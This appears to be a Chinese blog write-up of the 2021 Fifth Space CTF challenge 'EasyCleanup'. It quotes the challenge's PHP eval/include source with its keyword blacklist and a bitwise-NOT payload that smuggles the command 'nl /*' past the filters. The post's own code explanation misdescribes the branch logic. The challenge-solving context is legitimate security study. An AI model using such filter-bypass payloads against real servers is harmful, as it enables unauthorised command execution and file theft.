---
title: "[第五空间 2021] EasyCleanup：15 字符与 8 字母数字限制下取反构造 system 命令执行（2 图）"
date: 2026-12-18 22:09:00 +0800
categories: [CTF竞赛]
tags: [第五空间 2021, PHP, 无字母数字RCE, 取反绕过, system, eval, NSSCTF]
---

{% raw %}
先读源码：`mode=eval` 分支对 `$shell` 同时卡三道关，`strlen($shell) > 15`、`filter($shell)` 黑名单（含 `$_`、`?`、`:`、`^`、`+`、`-`、`%`、`*`、`反引号` 等）以及 `checkNums($shell)` 限制字母数字总数不超过 8；`file` 分支长度超过 15 或命中黑名单也会 `exit("hacker")`。绕过方式是按位取反，把不可打印字节还原成命令字符，最终只用一条 `?mode=eval&shell=system(~%91%93%DF%D0%D5);` 就过了长度与字符计数限制（取反还原为 `nl /*`），拿到 `NSSCTF{ea0db3e2-1063-42d5-9d20-4136ecef23cf}`。笔记记录了自己反复试脚本、最后发现这条非预期一句话的过程，附完整过滤函数与 2 张执行结果截图。

## [第五空间 2021]EasyCleanup
```
 <?php
if(!isset($_GET['mode'])){
    highlight_file(__file__);
}else if($_GET['mode'] == "eval"){
    $shell = isset($_GET['shell']) ? $_GET['shell'] : 'phpinfo();';
    if(strlen($shell) > 15 | filter($shell) | checkNums($shell)) exit("hacker");
    eval($shell);
}

if(isset($_GET['file'])){
    if(strlen($_GET['file']) > 15 | filter($_GET['file'])) exit("hacker");
    include $_GET['file'];
}

function filter($var){
    $banned = ["while", "for", "\$_", "include", "env", "require", "?", ":", "^", "+", "-", "%", "*", "`"];

    foreach($banned as $ban){
        if(strstr($var, $ban)) return True;
    }

    return False;
}

function checkNums($var){
    $alphanum = 'abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ';
    $cnt = 0;
    for($i = 0; $i < strlen($alphanum); $i++){
        for($j = 0; $j < strlen($var); $j++){
            if($var[$j] == $alphanum[$i]){
                $cnt += 1;
                if($cnt > 8) return True;
            }
        }
    }
    return False;
}
?>
```
代码分析
```
if(!isset($_GET['mode'])){
    highlight_file(__file__);
}else if($_GET['mode'] == "eval"){
    $shell = isset($_GET['shell']) ? $_GET['shell'] : 'phpinfo();';
    if(strlen($shell) > 15 | filter($shell) | checkNums($shell)) exit("hacker");
    eval($shell);
}
```
传入get参数mode
如果mode为eval就执行phpinfo，如果不是就执行传入的参数
并且还有好几个过滤的对应下面的几个正则
```
?mode=eval&shell=system(~%91%93%DF%D0%D5);
```
![image-20261218215538-efotx5d](https://toxic1-sudo.github.io/assets/posts/x5space2021-easycleanup-bitwise-not-rce/image-20261218215538-efotx5d.png)
一直在看脚本怎么编写，直到遇见一个大佬写的简单的一句话
```
?mode=eval&shell=system(~%91%93%DF%D0%D5);
```
![image-20261218220955-8bv693b](https://toxic1-sudo.github.io/assets/posts/x5space2021-easycleanup-bitwise-not-rce/image-20261218220955-8bv693b.png)
这个可以说是非预期了
```
NSSCTF{ea0db3e2-1063-42d5-9d20-4136ecef23cf}
```
{% endraw %}
